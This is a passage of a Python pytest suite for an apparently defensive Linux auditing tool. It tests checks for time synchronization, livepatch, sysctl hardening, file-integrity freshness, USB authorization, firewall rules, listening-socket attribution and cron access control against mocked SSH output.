        assert "NTS sources active" in result.details
        assert "clock skew" in result.details

    def test_ntp_inactive_warns(self):
        """timedatectl NTP=no is a hardening gap, not a failure."""
        from auditless.checks import check_time_sync_extended

        ssh = self._session("NTP=no\nNTPSynchronized=no\n")
        result = check_time_sync_extended(ssh)
        assert result.status == "warn"
        assert "inactive" in result.details
        assert result.status != "fail"

    def test_not_synchronized_warns(self):
        """An active but unsynchronized NTP client warns."""
        from auditless.checks import check_time_sync_extended

        ssh = self._session("NTP=yes\nNTPSynchronized=no\n")
        result = check_time_sync_extended(ssh)
        assert result.status == "warn"
        assert "not synchronized" in result.details

    def test_high_skew_warns(self):
        """Skew above the threshold warns without failing the host."""
        from auditless.checks import check_time_sync_extended

        chrony = self._CHRONY.replace(
            "0.000012345 seconds slow", "2.500000 seconds slow"
        )
        ssh = self._session(self._TIMEDATECTL, chrony, self._CONFIG)
        result = check_time_sync_extended(ssh)
        assert result.status == "warn"
        assert "exceeds 1s threshold" in result.details

    def test_non_nts_chrony_sources_warn(self):
        """Chrony sources without NTS authentication warn."""
        from auditless.checks import check_time_sync_extended

        config = "FILE:/etc/chrony.conf\nserver pool.ntp.org iburst\n"
        chrony = (
            "CHRONY_PRESENT\n"
            "System time     : 0.000001 seconds fast of NTP time\n"
            "===AUTHDATA\n"
            "Name/IP address            Mode KeyID Type KLen Expiry\n"
            "pool.ntp.org               NTP      0    0    0     0\n"
        )
        ssh = self._session(self._TIMEDATECTL, chrony, config)
        result = check_time_sync_extended(ssh)
        assert result.status == "warn"
        assert "without NTS authentication" in result.details

    def test_commented_nts_source_is_not_counted(self):
        """A commented-out NTS source is benign, not a claimed NTS config."""
        from auditless.checks import check_time_sync_extended

        config = "FILE:/etc/chrony.conf\n# pool time.cloudflare.com nts\n"
        ssh = self._session(
            self._TIMEDATECTL,
            "CHRONY_PRESENT\nSystem time : 0.000001 seconds fast\n===AUTHDATA\n",
            config,
        )
        result = check_time_sync_extended(ssh)
        assert result.status == "pass"

    def test_timesyncd_only_host_passes_without_nts_warning(self):
        """systemd-timesyncd hosts have no chrony NTS to flag (false-positive guard)."""
        from auditless.checks import check_time_sync_extended

        ssh = self._session(
            self._TIMEDATECTL,
            "CHRONY_ABSENT\n",
            "",
            "Offset: +2.500ms\n",
        )
        result = check_time_sync_extended(ssh)
        assert result.status == "pass"
        assert "NTS" not in result.details
        assert "clock skew 0.003s" in result.details

    def test_subsecond_timesync_offset_is_below_threshold(self):
        """A sub-second timedatectl offset does not trip the skew threshold."""
        from auditless.checks import check_time_sync_extended

        ssh = self._session(
            self._TIMEDATECTL,
            "CHRONY_ABSENT\n",
            "",
            "Offset: 900000us\n",
        )
        result = check_time_sync_extended(ssh)
        assert result.status == "pass"
        assert "clock skew 0.900s" in result.details

    def test_no_tooling_is_unknown(self):
        """Absent timedatectl/chrony is unknown, not a false pass."""
        from auditless.checks import check_time_sync_extended

        ssh = self._session("", "", "", "", code=1)
        result = check_time_sync_extended(ssh)
        assert result.status == "unknown"
        assert result.test_id == "TIME-3105"

    def test_never_fails(self):
        """Report-only contract: no input may produce FAIL."""
        from auditless.checks import check_time_sync_extended

        for timedatectl, chrony, config, timesync in (
            ("", "", "", ""),
            ("garbage $$$ output\n", "CHRONY_PRESENT\n", "FILE:/x\n", ""),
            ("NTP=no\nNTPSynchronized=no\n", "", "", "Offset: +99s\n"),
            (self._TIMEDATECTL, self._CHRONY, "FILE:/x\nserver nts\n", ""),
        ):
            ssh = self._session(timedatectl, chrony, config, timesync)
            assert check_time_sync_extended(ssh).status != "fail"


class TestCheckKernelLivepatch:
    """Tests for kernel livepatch status (KRNL-5790). Report-only: never FAIL."""

    _host_seq = 0

    def _session(self, output, code=0):
        from unittest.mock import Mock

        TestCheckKernelLivepatch._host_seq += 1
        hostname = f"livepatch-test-{TestCheckKernelLivepatch._host_seq}"
        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = lambda command, timeout=10.0: (code, output, "")
        return ssh

    def test_no_tooling_is_unknown(self):
        """Absent tooling is informational unknown, excluded from scoring."""
        from auditless.checks import check_kernel_livepatch

        ssh = self._session("", code=1)
        result = check_kernel_livepatch(ssh, "")
        assert result.status == "unknown"
        assert result.test_id == "KRNL-5790"

    def test_canonical_active_passes(self):
        """Enabled Canonical Livepatch with applied patches is clean."""
        from auditless.checks import check_kernel_livepatch

        ssh = self._session(
            "/usr/bin/canonical-livepatch\n"
            "status: enabled\n"
            "patch state: applied\n"
        )
        result = check_kernel_livepatch(ssh, "")
        assert result.status == "pass"

    def test_canonical_disabled_warns(self):
        """Installed but not enabled warns (never fails)."""
        from auditless.checks import check_kernel_livepatch

        ssh = self._session(
            "/usr/bin/canonical-livepatch\n"
            "Machine is not enabled. Please run `pro enable`.\n"
        )
        result = check_kernel_livepatch(ssh, "")
        assert result.status == "warn"

    def test_kpatch_loaded_passes(self):
        """Loaded kpatch modules pass."""
        from auditless.checks import check_kernel_livepatch

        ssh = self._session(
            "/usr/bin/kpatch\nLoaded patch modules:\nkpatch_5_15_0_91\n"
        )
        result = check_kernel_livepatch(ssh, "")
        assert result.status == "pass"

    def test_kpatch_idle_warns(self):
        """kpatch present with no loaded patches warns."""
        from auditless.checks import check_kernel_livepatch

        ssh = self._session("/usr/bin/kpatch\nLoaded patch modules:\n")
        result = check_kernel_livepatch(ssh, "")
        assert result.status == "warn"

    def test_sysfs_enabled_passes(self):
        """A live /sys/kernel/livepatch enabled flag passes."""
        from auditless.checks import check_kernel_livepatch

        ssh = self._session("/sys/kernel/livepatch/kpatch_5_15_0_91/enabled:1\n")
        result = check_kernel_livepatch(ssh, "")
        assert result.status == "pass"

    def test_never_fails(self):
        """Report-only contract: no input may produce FAIL."""
        from auditless.checks import check_kernel_livepatch

        for output in (
            "",
            "garbage $$$ output\n",
            "/usr/bin/canonical-livepatch\nstatus: unknown-thing\n",
        ):
            ssh = self._session(output)
            assert check_kernel_livepatch(ssh, "").status != "fail"


class TestCheckRebootRequiredLivepatch:
    """Tests for reboot-required correlation with livepatch (KERN-5830)."""

    _host_seq = 0

    def _session(self, reboot_present, livepatch_output=""):
        from unittest.mock import Mock

        TestCheckRebootRequiredLivepatch._host_seq += 1
        hostname = f"reboot-livepatch-test-{TestCheckRebootRequiredLivepatch._host_seq}"
        commands = []

        def fake_run(command, timeout=10.0):
            commands.append(command)
            if "reboot-required" in command:
                return (0 if reboot_present else 1), "", ""
            return 0, livepatch_output, ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        ssh.commands = commands
        return ssh

    def test_reboot_without_livepatch_keeps_warning(self):
        """No livepatch leaves the historical warning and text unchanged."""
        from auditless.checks import check_reboot_required

        ssh = self._session(True, "")
        result = check_reboot_required(ssh)
        assert result.status == "warn"
        assert result.details == "/var/run/reboot-required present"
        assert result.recommendation == "Schedule a reboot during maintenance window"
        assert result.test_id == "KERN-5830"

    def test_reboot_with_canonical_livepatch_scores_softer(self):
        """Active Canonical Livepatch softens pending reboot to a pass."""
        from auditless.checks import check_reboot_required

        ssh = self._session(
            True,
            "/usr/bin/canonical-livepatch\n"
            "status: enabled\n"
            "patch state: applied\n",
        )
        result = check_reboot_required(ssh)
        assert result.status == "pass"
        assert "livepatch" in result.details.lower()
        assert "reboot" in result.recommendation.lower()
        assert result.test_id == "KERN-5830"

    def test_reboot_with_kpatch_loaded_scores_softer(self):
        """Loaded kpatch modules also soften the pending-reboot finding."""
        from auditless.checks import check_reboot_required

        ssh = self._session(
            True,
            "/usr/bin/kpatch\nLoaded patch modules:\nkpatch_5_15_0_91\n",
        )
        assert check_reboot_required(ssh).status == "pass"

    def test_reboot_with_sysfs_livepatch_scores_softer(self):
        """A live sysfs livepatch flag also softens the finding."""
        from auditless.checks import check_reboot_required

        ssh = self._session(True, "/sys/kernel/livepatch/kpatch_5_15_0_91/enabled:1\n")
        assert check_reboot_required(ssh).status == "pass"

    def test_reboot_with_idle_livepatch_still_warns(self):
        """Installed-but-idle livepatch tooling does not soften the finding."""
        from auditless.checks import check_reboot_required

        ssh = self._session(
            True,
            "/usr/bin/canonical-livepatch\n"
            "Machine is not enabled. Please run `pro enable`.\n",
        )
        result = check_reboot_required(ssh)
        assert result.status == "warn"
        assert result.details == "/var/run/reboot-required present"

    def test_no_reboot_flag_does_not_probe_livepatch(self):
        """Without a pending reboot the check keeps its single probe."""
        from auditless.checks import check_reboot_required

        ssh = self._session(False, "status: enabled\n")
        result = check_reboot_required(ssh)
        assert result.status == "pass"
        assert result.details == "No reboot-required flag"
        assert not any("canonical-livepatch" in cmd for cmd in ssh.commands)


class TestCheckSysctlExtended:
    """Tests for extended sysctl hardening (KERN-5822)."""

    _host_seq = 0

    def _session(self, outputs, code=0):
        from unittest.mock import Mock

        TestCheckSysctlExtended._host_seq += 1
        hostname = f"sysctlext-test-{TestCheckSysctlExtended._host_seq}"

        def fake_run(command, timeout=10.0):
            if "perf_event_paranoid" in command:
                return code, outputs[1] if len(outputs) > 1 else "", ""
            return code, outputs[0], ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    _HARDENED = (
        "kernel.unprivileged_bpf_disabled = 2\n"
        "kernel.unprivileged_userns_clone = 0\n"
        "net.ipv4.ip_forward = 0\n"
        "net.ipv6.conf.all.forwarding = 0\n"
        "fs.protected_hardlinks = 1\n"
        "fs.protected_symlinks = 1\n"
        "net.ipv4.tcp_syncookies = 1\n"
    )

    def test_hardened_passes(self):
        """Fully hardened extended set (incl. paranoid=4) passes."""
        from auditless.checks import check_sysctl_extended

        ssh = self._session([self._HARDENED, "kernel.perf_event_paranoid = 4\n"])
        result = check_sysctl_extended(ssh)
        assert result.status == "pass"
        assert result.test_id == "KERN-5822"

    def test_bpf_enabled_warns(self):
        """Unprivileged BPF allowed is a hardening gap."""
        from auditless.checks import check_sysctl_extended

        out = self._HARDENED.replace(
            "kernel.unprivileged_bpf_disabled = 2",
            "kernel.unprivileged_bpf_disabled = 0",
        )
        ssh = self._session([out, "kernel.perf_event_paranoid = 2\n"])
        result = check_sysctl_extended(ssh)
        assert result.status == "warn"
        assert "unprivileged_bpf_disabled" in result.details

    def test_forwarding_warns(self):
        """IP forwarding on warns."""
        from auditless.checks import check_sysctl_extended

        out = self._HARDENED.replace(
            "net.ipv4.ip_forward = 0", "net.ipv4.ip_forward = 1"
        )
        ssh = self._session([out, "kernel.perf_event_paranoid = 2\n"])
        result = check_sysctl_extended(ssh)
        assert result.status == "warn"
        assert "ip_forward" in result.details

    def test_paranoid_low_warns(self):
        """perf_event_paranoid=1 warns; >=2 is accepted."""
        from auditless.checks import check_sysctl_extended

        ssh = self._session([self._HARDENED, "kernel.perf_event_paranoid = 1\n"])
        result = check_sysctl_extended(ssh)
        assert result.status == "warn"
        assert "perf_event_paranoid" in result.details

    def test_missing_keys_skipped(self):
        """Absent keys (old/RHEL kernels) skip without failing."""
        from auditless.checks import check_sysctl_extended

        out = (
            "net.ipv4.ip_forward = 0\n"
            "net.ipv6.conf.all.forwarding = 0\n"
            "fs.protected_hardlinks = 1\n"
            "fs.protected_symlinks = 1\n"
            "net.ipv4.tcp_syncookies = 1\n"
        )
        ssh = self._session([out, "kernel.perf_event_paranoid = 2\n"])
        result = check_sysctl_extended(ssh)
        assert result.status == "pass"

    def test_no_keys_unknown(self):
        """Zero readable keys is unknown, not a false pass."""
        from auditless.checks import check_sysctl_extended

        ssh = self._session(["", ""], code=0)
        result = check_sysctl_extended(ssh)
        assert result.status == "unknown"

    def test_sysctl_failed_unknown(self):
        """sysctl failure is unknown, not a false pass."""
        from auditless.checks import check_sysctl_extended

        ssh = self._session(["", ""], code=1)
        result = check_sysctl_extended(ssh)
        assert result.status == "unknown"


class TestCheckFileIntegrityFreshness:
    """Tests for FIM database freshness (item 47, FINT-4316)."""

    _host_seq = 0
    NOW = 1794000000

    def _session(self, presence, probe):
        from unittest.mock import Mock

        TestCheckFileIntegrityFreshness._host_seq += 1
        hostname = f"fim-test-{TestCheckFileIntegrityFreshness._host_seq}"

        def fake_run(command, timeout=10.0):
            if "for tool in" in command:
                return 0, presence, ""
            return 0, probe, ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    @pytest.fixture(autouse=True)
    def _restore_fim_age(self):
        """Keep the module-level FIM threshold isolated per test."""
        from auditless.checks import get_fim_max_age_days, set_fim_max_age_days

        original = get_fim_max_age_days()
        set_fim_max_age_days(None)
        yield
        set_fim_max_age_days(original)

    def _probe(self, *lines):
        return f"NOW:{self.NOW}\n" + "".join(line + "\n" for line in lines)

    def _stale_aide_session(self):
        """AIDE with an old DB and a cron schedule."""
        return self._session(
            "aide",
            self._probe(
                f"AIDE_DB:{self.NOW - 100 * 86400}",
                "/etc/cron.daily/aide",
            ),
        )

    def test_default_fim_threshold_is_90_days(self):
        """Without a profile the threshold stays at 90 days."""
        from auditless.checks import check_file_integrity_tools, get_fim_max_age_days

        assert get_fim_max_age_days() == 90
        result = check_file_integrity_tools(self._stale_aide_session())
        assert result.status == "warn"
        assert "90 days" in result.details

    def test_custom_fim_threshold_changes_verdict_and_text(self):
        """A configured threshold drives both the verdict and problem text."""
        from auditless.checks import check_file_integrity_tools, set_fim_max_age_days

        set_fim_max_age_days(120)
        result = check_file_integrity_tools(self._stale_aide_session())
        assert result.status == "pass"

        set_fim_max_age_days(30)
        result = check_file_integrity_tools(self._stale_aide_session())
        assert result.status == "warn"
        assert "30 days" in result.details

    def test_custom_fim_threshold_tripwire_text(self):
        """Tripwire staleness wording uses the configured threshold too."""
        from auditless.checks import check_file_integrity_tools, set_fim_max_age_days

        set_fim_max_age_days(30)
        ssh = self._session(
            "tripwire",
            self._probe(
                f"TRIPWIRE_DB:{self.NOW - 100 * 86400}",
                "tripwire-check.timer",
            ),
        )
        result = check_file_integrity_tools(ssh)
        assert result.status == "warn"
        assert "Tripwire database older than 30 days" in result.details

    @pytest.mark.parametrize("bad", [0, -5, 3651, 30.0, "soon", True])
    def test_bad_fim_threshold_falls_back_without_crash(self, bad):
        """Invalid thresholds never crash the check and revert to 90 days."""
        from auditless.checks import (
            check_file_integrity_tools,
            get_fim_max_age_days,
            set_fim_max_age_days,
        )

        set_fim_max_age_days(bad)
        assert get_fim_max_age_days() == 90
        result = check_file_integrity_tools(self._stale_aide_session())
        assert result.status == "warn"
        assert "90 days" in result.details

    def test_no_tools_warns(self):
        """No FIM tooling still warns as before."""
        from auditless.checks import check_file_integrity_tools

        ssh = self._session("", "")
        result = check_file_integrity_tools(ssh)
        assert result.status == "warn"
        assert "No file integrity" in result.details

    def test_aide_fresh_passes(self):
        """AIDE with fresh DB and cron schedule passes."""
        from auditless.checks import check_file_integrity_tools

        ssh = self._session(
            "aide",
            self._probe(
                f"AIDE_DB:{self.NOW - 86400}",
                "/etc/cron.daily/aide",
            ),
        )
        result = check_file_integrity_tools(ssh)
        assert result.status == "pass"
        assert "AIDE" in result.details
        assert result.test_id == "FINT-4316"

    def test_aide_uninitialized_warns(self):
        """AIDE binary with no database warns (presence is not enough)."""
        from auditless.checks import check_file_integrity_tools

        ssh = self._session("aide", self._probe())
        result = check_file_integrity_tools(ssh)
        assert result.status == "warn"
        assert "not initialized" in result.details

    def test_aide_unscheduled_warns(self):
        """AIDE with DB but no scheduled checks warns."""
        from auditless.checks import check_file_integrity_tools

        ssh = self._session("aide", self._probe(f"AIDE_DB:{self.NOW - 86400}"))
        result = check_file_integrity_tools(ssh)
        assert result.status == "warn"
        assert "no scheduled checks" in result.details.lower()

    def test_aide_stale_warns(self):
        """AIDE database older than 90 days warns despite schedule."""
        from auditless.checks import check_file_integrity_tools

        ssh = self._session(
            "aide",
            self._probe(
                f"AIDE_DB:{self.NOW - 100 * 86400}",
                "/etc/cron.daily/aide",
            ),
        )
        result = check_file_integrity_tools(ssh)
        assert result.status == "warn"
        assert "90 days" in result.details

    def test_tripwire_timer_passes(self):
        """Tripwire with DB and systemd timer passes."""
        from auditless.checks import check_file_integrity_tools

        ssh = self._session(
            "tripwire",
            self._probe(
                f"TRIPWIRE_DB:{self.NOW - 86400}",
                "tripwire-check.timer",
            ),
        )
        result = check_file_integrity_tools(ssh)
        assert result.status == "pass"

    def test_ossec_running_passes(self):
        """OSSEC with live syscheck daemon passes."""
        from auditless.checks import check_file_integrity_tools

        ssh = self._session("ossec-control", self._probe("OSSEC_PROC:running"))
        result = check_file_integrity_tools(ssh)
        assert result.status == "pass"

    def test_ossec_dead_warns(self):
        """OSSEC installed with dead daemons warns."""
        from auditless.checks import check_file_integrity_tools

        ssh = self._session("ossec-control", self._probe())
        result = check_file_integrity_tools(ssh)
        assert result.status == "warn"
        assert "not running" in result.details

    def test_samhain_running_passes(self):
        """Samhain with DB and running daemon passes."""
        from auditless.checks import check_file_integrity_tools

        ssh = self._session(
            "samhain",
            self._probe(
                f"SAMHAIN_DB:{self.NOW - 86400}",
                "SAMHAIN_PROC:running",
            ),
        )
        result = check_file_integrity_tools(ssh)
        assert result.status == "pass"

    def test_unreadable_probe_unknown(self):
        """Tools present but unreadable freshness is unknown, not pass."""
        from auditless.checks import check_file_integrity_tools

        ssh = self._session("aide", "")
        result = check_file_integrity_tools(ssh)
        assert result.status == "unknown"


class TestCheckUsbAuthorization:
    """Tests for USB device authorization (item 48, USB-1000)."""

    _host_seq = 0

    def _session(self, stage1, probe):
        from unittest.mock import Mock

        TestCheckUsbAuthorization._host_seq += 1
        hostname = f"usb-test-{TestCheckUsbAuthorization._host_seq}"

        def fake_run(command, timeout=10.0):
            if "lsmod" in command:
                return 0, stage1, ""
            return 0, probe, ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    def test_module_loaded_warns(self):
        """Loaded usb-storage without modprobe kill still warns."""
        from auditless.checks import check_usb_storage

        ssh = self._session("usb_storage 12345 0\n", "")
        result = check_usb_storage(ssh, "")
        assert result.status == "warn"
        assert "loaded and not disabled" in result.details

    def test_no_subsystem_passes_na(self):
        """Container/VM without USB subsystem passes as not applicable."""
        from auditless.checks import check_usb_storage

        ssh = self._session(
            "install usb-storage /bin/true",
            "USBGUARD_RULES:0\nUSBGUARD_ACTIVE:inactive\n",
        )
        result = check_usb_storage(ssh, "")
        assert result.status == "pass"
        assert "not applicable" in result.details
        assert result.test_id == "USB-1000"

    def test_authorized_default_zero_passes(self):
        """Kernel default-deny for new devices passes."""
        from auditless.checks import check_usb_storage

        ssh = self._session(
            "install usb-storage /bin/true",
            "AUTH_DEFAULT:0\nusb1\nUSBGUARD_RULES:0\nUSBGUARD_ACTIVE:inactive\n",
        )
        result = check_usb_storage(ssh, "")
        assert result.status == "pass"
        assert "authorized_default=0" in result.details

    def test_usbguard_active_passes(self):
        """Active USBGuard policy with rules passes."""
        from auditless.checks import check_usb_storage

        ssh = self._session(
            "install usb-storage /bin/true",
            "AUTH_DEFAULT:1\nusb1\n/usr/bin/usbguard\n"
            "USBGUARD_RULES:12\nUSBGUARD_ACTIVE:active\n",
        )
        result = check_usb_storage(ssh, "")
        assert result.status == "pass"
        assert "USBGuard" in result.details

    def test_default_allow_no_policy_warns(self):
        """authorized_default=1 with no policy control warns."""
        from auditless.checks import check_usb_storage

        ssh = self._session(
            "install usb-storage /bin/true",
            "AUTH_DEFAULT:1\nusb1\nUSBGUARD_RULES:0\nUSBGUARD_ACTIVE:inactive\n",
        )
        result = check_usb_storage(ssh, "")
        assert result.status == "warn"
        assert "authorized by default" in result.details

    def test_udisks_rules_pass_with_note(self):
        """UDISKS polkit rules pass with a hardening suggestion."""
        from auditless.checks import check_usb_storage

        ssh = self._session(
            "install usb-storage /bin/true",
            "AUTH_DEFAULT:1\nusb1\nUSBGUARD_RULES:0\n"
            "USBGUARD_ACTIVE:inactive\nUDISKS_RULE:yes\n",
        )
        result = check_usb_storage(ssh, "")
        assert result.status == "pass"
        assert "UDISKS" in result.details

    def test_authorized_default_unset_warns(self):
        """authorized_default=-1 (compiled default = allow) warns."""
        from auditless.checks import check_usb_storage

        ssh = self._session(
            "install usb-storage /bin/true",
            "AUTH_DEFAULT:-1\nusb1\nUSBGUARD_RULES:0\nUSBGUARD_ACTIVE:inactive\n",
        )
        result = check_usb_storage(ssh, "")
        assert result.status == "warn"
        assert "authorized by default" in result.details


class TestCheckFirewallRichRules:
    """Tests for firewall rich-rules audit (item 49, FIRE-4512)."""

    _host_seq = 0

    def _session(self, stage1, probe, code=0):
        from unittest.mock import Mock

        TestCheckFirewallRichRules._host_seq += 1
        hostname = f"fw-test-{TestCheckFirewallRichRules._host_seq}"

        def fake_run(command, timeout=10.0):
            if "ufw status; " in command or "firewall-cmd --state" in command:
                return code, stage1, ""
            return 0, probe, ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    _HARDENED_IPT = (
        "-P INPUT DROP\n"
        "-P FORWARD DROP\n"
        "-A INPUT -i lo -j ACCEPT\n"
        "-A INPUT -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT\n"
        '-A INPUT -m limit --limit 5/min -j LOG --log-prefix "iptables denied: "\n'
    )

    def test_inactive_warns(self):
        """Inactive firewall still warns as before."""
        from auditless.checks import check_firewall

        ssh = self._session("Status: inactive\n", "")
        result = check_firewall(ssh, "")
        assert result.status == "warn"
        assert "inactive" in result.details.lower()

    def test_hardened_iptables_passes(self):
        """Full rich ruleset passes with all four controls named."""
        from auditless.checks import check_firewall

        ssh = self._session("Status: active\n", self._HARDENED_IPT)
        result = check_firewall(ssh, "")
        assert result.status == "pass"
        assert "default-deny" in result.details
        assert "loopback" in result.details
        assert "established" in result.details
        assert "logging" in result.details
        assert result.test_id == "FIRE-4512"

    def test_open_policy_warns(self):
        """ACCEPT-by-default policy warns even when active."""
        from auditless.checks import check_firewall

        probe = self._HARDENED_IPT.replace("-P INPUT DROP", "-P INPUT ACCEPT")
        ssh = self._session("Status: active\n", probe)
        result = check_firewall(ssh, "")
        assert result.status == "warn"
        assert "default-deny" in result.details

    def test_missing_logging_warns(self):
        """No LOG target warns about logging specifically."""
        from auditless.checks import check_firewall

        probe = "\n".join(
            line for line in self._HARDENED_IPT.splitlines() if "-j LOG" not in line
        )
        ssh = self._session("Status: active\n", probe + "\n")
        result = check_firewall(ssh, "")
        assert result.status == "warn"
        assert "logging" in result.details

    def test_nft_ruleset_passes(self):
        """nftables backend signals are understood."""
        from auditless.checks import check_firewall

        probe = (
            "table inet filter {\n"
            "\tchain input {\n"
            "\t\ttype filter hook input priority 0; policy drop;\n"
            '\t\tiif "lo" accept\n'
            "\t\tct state established,related accept\n"
            '\t\tlog prefix "nft denied: "\n'
            "\t}\n"
            "}\n"
        )
        ssh = self._session("table inet filter\n", probe)
        result = check_firewall(ssh, "")
        assert result.status == "pass"

    def test_ufw_verbose_passes(self):
        """ufw default-deny plus before.rules evidence passes."""
        from auditless.checks import check_firewall

        probe = (
            "Status: active\n"
            "Logging: on (low)\n"
            "Default: deny (incoming), allow (outgoing), disabled (routed)\n"
            "-A ufw-before-input -i lo -j ACCEPT\n"
            "-A ufw-before-input -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT\n"
        )
        ssh = self._session("Status: active\n", probe)
        result = check_firewall(ssh, "")
        assert result.status == "pass"

    def test_unreadable_rules_unknown(self):
        """Active but unreadable ruleset is unknown, not a pass."""
        from auditless.checks import check_firewall

        ssh = self._session("Status: active\n", "")
        result = check_firewall(ssh, "")
        assert result.status == "unknown"


class TestCheckSocketAttribution:
    """Tests for socket -> process -> package attribution (item 50)."""

    _host_seq = 0

    _SS_SSHD = "tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* " 'users:(("sshd",pid=101,fd=3))'
    _SS_NGINX = (
        "tcp LISTEN 0 511 0.0.0.0:80 0.0.0.0:* " 'users:(("nginx",pid=202,fd=6))'
    )

    def _session(self, ss_out, attr_out):
        from unittest.mock import Mock

        TestCheckSocketAttribution._host_seq += 1
        hostname = f"sockattr-test-{TestCheckSocketAttribution._host_seq}"

        def fake_run(command, timeout=10.0):
            if "for pid in" in command:
                return 0, attr_out, ""
            return 0, ss_out, ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    def test_attributed_passes(self):
        """Listeners owned by packages pass with attribution counts."""
        from auditless.checks import check_listening_services

        attr = (
            "PID:101\nEXE:/usr/sbin/sshd\n/usr/sbin/sshd -D\n\n"
            "openssh-server: /usr/sbin/sshd\n"
            "PID:202\nEXE:/usr/sbin/nginx\nnginx: master process\n\n"
            "nginx: /usr/sbin/nginx\n"
        )
        ssh = self._session(f"{self._SS_SSHD}\n{self._SS_NGINX}\n", attr)
        result = check_listening_services(ssh)
        assert result.status == "pass"
        assert "2/2 attributed" in result.details
        assert result.test_id == "NETW-3030"

    def test_rogue_tmp_binary_warns(self):
        """Unpackaged listener from /tmp warns as possible rogue."""
        from auditless.checks import check_listening_services

        ss_evil = (
            "tcp LISTEN 0 5 0.0.0.0:4444 0.0.0.0:* " 'users:(("evil",pid=666,fd=3))'
        )
        attr = "PID:666\nEXE:/tmp/evil\n/tmp/evil --listen\n\nPKG:none\n"
        ssh = self._session(f"{self._SS_SSHD}\n{ss_evil}\n", attr)
        result = check_listening_services(ssh)
        assert result.status == "warn"
        assert "rogue" in result.details.lower()
        assert "4444" in result.details

    def test_deleted_exe_warns(self):
        """Listener on a deleted executable warns."""
        from auditless.checks import check_listening_services

        ss_del = (
            "tcp LISTEN 0 5 0.0.0.0:5555 0.0.0.0:* " 'users:(("gone",pid=777,fd=3))'
        )
        attr = "PID:777\nEXE:/usr/bin/gone (deleted)\n/usr/bin/gone\n\nPKG:none\n"
        ssh = self._session(ss_del + "\n", attr)
        result = check_listening_services(ssh)
        assert result.status == "warn"

    def test_no_visibility_unknown(self):
        """Public listeners with no process info are unknown, not pass."""
        from auditless.checks import check_listening_services

        ssh = self._session("tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:*\n", "")
        result = check_listening_services(ssh)
        assert result.status == "unknown"

    def test_kernel_thread_skipped(self):
        """Kernel-thread listeners (no exe/cmdline) are benign."""
        from auditless.checks import check_listening_services

        attr = (
            "PID:101\nEXE:/usr/sbin/sshd\n/usr/sbin/sshd -D\n\n"
            "openssh-server: /usr/sbin/sshd\n"
            "PID:2\nEXE:\n\n\n"
        )
        ss_k = "tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* " 'users:(("sshd",pid=101,fd=3))'
        ssh = self._session(ss_k + "\n", attr)
        result = check_listening_services(ssh)
        assert result.status == "pass"

    def test_many_listeners_warns(self):
        """>15 public listeners still warns without attribution cost."""
        from auditless.checks import check_listening_services

        from unittest.mock import Mock

        lines = "\n".join(
            f"tcp LISTEN 0 128 0.0.0.0:{8000 + i} 0.0.0.0:* "
            f'users:(("svc{i}",pid={1000 + i},fd=3))'
            for i in range(16)
        )
        ssh = Mock()
        ssh._client = None
        ssh.hostname = "sockattr-many"
        seen = []
        ssh.run = lambda command, timeout=10.0: (
            seen.append(command) or (0, lines + "\n", "")
        )
        result = check_listening_services(ssh)
        assert result.status == "warn"
        assert "16" in result.details
        assert not any("for pid in" in c for c in seen)

    def test_parse_helpers(self):
        """Unit-cover the ss/attribution parsers."""
        from auditless.checks import _parse_attribution, _parse_ss_process

        assert _parse_ss_process(self._SS_SSHD) == ("sshd", "101")
        assert _parse_ss_process("tcp LISTEN 0 1 0.0.0.0:1 0.0.0.0:*") == (
            "",
            "",
        )
        parsed = _parse_attribution("PID:9\nEXE:/bin/x\n/bin/x -d\n\npkg: /bin/x\n")
        assert parsed == {"9": ("/bin/x", "/bin/x -d", "pkg: /bin/x")}
        assert _parse_attribution("garbage\n") == {}


class TestCheckCronAllowDeny:
    """Tests for cron/at allow-deny + world-writable jobs (item 51)."""

    _host_seq = 0

    _STAGE1_CLEAN = "2\n3\n1\n0\n12\n"

    def _session(self, stage1, probe):
        from unittest.mock import Mock

        TestCheckCronAllowDeny._host_seq += 1
        hostname = f"cron-test-{TestCheckCronAllowDeny._host_seq}"

        def fake_run(command, timeout=10.0):
            if "cron.daily" in command and "perm -0002" not in command:
                return 0, stage1, ""
            return 0, probe, ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    def _probe(self, access, ww=()):
        lines = list(access) + ["---"] + list(ww)
        return "\n".join(lines) + "\n"

    def test_controlled_passes(self):
        """Allow files present and no ww jobs passes."""
        from auditless.checks import check_cron_and_timers

        ssh = self._session(
            self._STAGE1_CLEAN,
            self._probe(
                [
                    "-rw------- 1 root root 6 Jan 1 2020 /etc/cron.allow",
                    "-rw------- 1 root root 6 Jan 1 2020 /etc/at.allow",
                ]
            ),
        )
        result = check_cron_and_timers(ssh)
        assert result.status == "pass"
        assert "access controlled" in result.details
        assert result.test_id == "SCHD-7230"

    def test_world_writable_warns(self):
        """World-writable job file warns even when counts are clean."""
        from auditless.checks import check_cron_and_timers

        ssh = self._session(
            self._STAGE1_CLEAN,
            self._probe(
                ["-rw------- 1 root root 6 Jan 1 2020 /etc/cron.allow"],
                ["/etc/cron.d/sneaky"],
            ),
        )
        result = check_cron_and_timers(ssh)
        assert result.status == "warn"
        assert "world-writable" in result.details
        assert "sneaky" in result.details

    def test_missing_allow_files_warns(self):
        """No allow/deny files warns about unrestricted scheduling."""
        from auditless.checks import check_cron_and_timers

        ssh = self._session(self._STAGE1_CLEAN, self._probe([]))
        result = check_cron_and_timers(ssh)
        assert result.status == "warn"
        assert "cron.allow" in result.details
        assert "at.allow" in result.details

    def test_deny_only_counts_as_controlled(self):
        """cron.deny alone still gates scheduling (partial control)."""
